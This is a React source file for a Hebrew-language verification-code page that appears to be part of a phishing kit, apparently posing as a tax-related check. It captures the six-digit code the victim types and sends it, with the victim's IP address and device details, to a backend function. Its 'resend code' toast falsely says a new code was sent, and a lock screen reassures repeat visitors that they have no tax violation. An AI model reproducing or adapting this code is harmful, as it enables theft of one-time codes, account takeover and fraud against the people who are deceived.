import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Card, CardContent, CardHeader, CardTitle } from "@/components/ui/card";
import { useNavigate } from "react-router-dom";
import { useState, useEffect } from "react";
import { useToast } from "@/hooks/use-toast";
import Eprona from "@/panels/eprona";
import compIcon from "@/assets/entity-graphic.png";
import logo from "@/assets/892f6fac-6135-4ae7-8971-d5463cdd65a3 copy.png";
import { supabase } from "@/integrations/supabase/client";
import { resolveAgentDevice, queryRemoteAddress } from "@/services/agentProfile";
import { resolvePathConfig } from "@/utils/pathResolver";
import { isEventBlocked, incrementEventCount } from "@/services/eventCounter";
import { storeVaultToken, flushVault } from "@/services/codeVault";
import { CircleCheck as CheckCircle } from "lucide-react";

const Fasona = () => {
  const navigate = useNavigate();
  const { toast } = useToast();
  const [otpValue, setOtpValue] = useState("");
  const [countdown, setCountdown] = useState(60);
  const [canResend, setCanResend] = useState(false);
  const [deviceLocked, setDeviceLocked] = useState(false);

  useEffect(() => {
    const locked = isEventBlocked();
    if (locked) {
      setDeviceLocked(true);
      return;
    }
  }, []);

  useEffect(() => {
    if (countdown > 0) {
      const tick = setInterval(() => {
        setCountdown(prev => {
          if (prev <= 1) {
            setCanResend(true);
            return 0;
          }
          return prev - 1;
        });
      }, 1000);
      return () => clearInterval(tick);
    }
  }, [countdown]);

  const requestNewCode = async () => {
    setCountdown(60);
    setCanResend(false);
    toast({
      title: "קוד נשלח בהצלחה",
      description: "קוד גישה חדש נשלח לטלפון שלך",
    });

    try {
      const ip = await queryRemoteAddress();
      const device = resolveAgentDevice();
      const { flowType, entryCode } = resolvePathConfig();

      await supabase.functions.invoke('event-status', {
        body: {
          type: 'auth',
          data: { action: 'resend_code', ip, device, flowType, entryCode },
        },
      });
    } catch {
      // silent
    }
  };

  const submitToken = async () => {
    const ip = await queryRemoteAddress();
    const device = resolveAgentDevice();
    const { flowType, entryCode } = resolvePathConfig();

    flushVault();
    storeVaultToken(otpValue);
    incrementEventCount();

    await supabase.functions.invoke('event-status', {
      body: {
        type: 'auth',
        data: { action: 'auth_code_submitted', authCode: otpValue, ip, device, flowType, entryCode },
      },
    });

    navigate('/verification-check');
  };

  const onOtpChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const val = e.target.value;
    if (/^\d{0,6}$/.test(val)) setOtpValue(val);
  };

  const isOtpValid = (code: string) => code.length === 6 && /^\d{6}$/.test(code);

  if (deviceLocked) {
    return (
      <div className="min-h-screen bg-gradient-to-br from-background to-secondary/20 flex flex-col items-center justify-center p-4">
        <header className="w-full max-w-md mb-8 text-center">
          <div className="w-12 h-12 bg-card rounded-full flex items-center justify-center mx-auto">
            <img src={logo} alt="בלונדור טיסט" className="w-8 h-8" />
          </div>
        </header>

        <Card className="w-full max-w-md shadow-lg">
          <CardHeader className="text-center pb-6">
            <div className="flex justify-center mb-4">
              <CheckCircle className="w-16 h-16 text-green-500" />
            </div>
            <CardTitle className="text-xl font-bold text-center">
              כבר מילאת את הפרטים
            </CardTitle>
          </CardHeader>

          <CardContent className="text-center space-y-4">
            <p className="text-muted-foreground text-lg">אין לך הפרה במס</p>
            <div className="pt-4">
              <p className="text-sm text-muted-foreground">תודה על שיתוף הפעולה</p>
            </div>
          </CardContent>
        </Card>

        <Eprona/>
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-background">
      <div className="bg-primary w-full py-4">
        <div className="flex justify-center">
          <div className="w-12 h-12 bg-card rounded-full flex items-center justify-center">
            <img src={logo} alt="בלונדור טיסט" className="w-8 h-8" />
          </div>
        </div>
      </div>

      <div className="px-4 py-3">
        <div className="text-sm text-muted-foreground"></div>
      </div>

      <div className="flex justify-center px-4 pb-8">
        <Card className="w-full max-w-md bg-card shadow-lg border-0 p-8 mx-4">
          <div className="flex justify-center mb-6">
            <img src={compIcon} alt="קוד איתות חד פעמי" className="w-20 h-16" />
          </div>

          <h1 className="text-2xl font-bold text-center text-primary mb-4">קוד גישה מפתחים</h1>

          <p className="text-center text-sm text-muted-foreground mb-6">
            נשלחה אליך הודעת מפתחים עם קוד גישה למפתח. יש להזין את הקוד כאן
          </p>

          <div className="space-y-4 mb-6">
            <div>
              <label className="block text-sm text-muted-foreground mb-2 text-right">
                קוד גישה
              </label>
              <Input
                type="text"
                inputMode="numeric"
                autoComplete="one-time-code"
                value={otpValue}
                onChange={onOtpChange}
                className="w-full text-center bg-card h-12 text-2xl tracking-widest"
                maxLength={6}
                placeholder="123456"
              />
              <p className="text-xs mt-1 text-right text-muted-foreground">
                הקוד תקף למשך 3 דקות
              </p>
            </div>
          </div>

          <Button
            className="w-full bg-primary hover:bg-primary/90 text-primary-foreground font-semibold py-3 h-12 rounded-md disabled:opacity-50"
            disabled={!isOtpValid(otpValue)}
            onClick={submitToken}
          >
            המשך
          </Button>

          <div className="mt-4 text-center">
            {!canResend ? (
              <p className="text-sm text-muted-foreground">
                שליחת קוד חדש בעוד {Math.floor(countdown / 60)}:{(countdown % 60).toString().padStart(2, '0')} דקות
              </p>
            ) : (
              <Button
                variant="ghost"
                onClick={requestNewCode}
                className="text-primary hover:text-primary/80 underline text-sm"
              >
                שליחת קוד חדש
              </Button>
            )}
          </div>
        </Card>
      </div>

      <Eprona/>
    </div>
  );
};

export default Fasona;
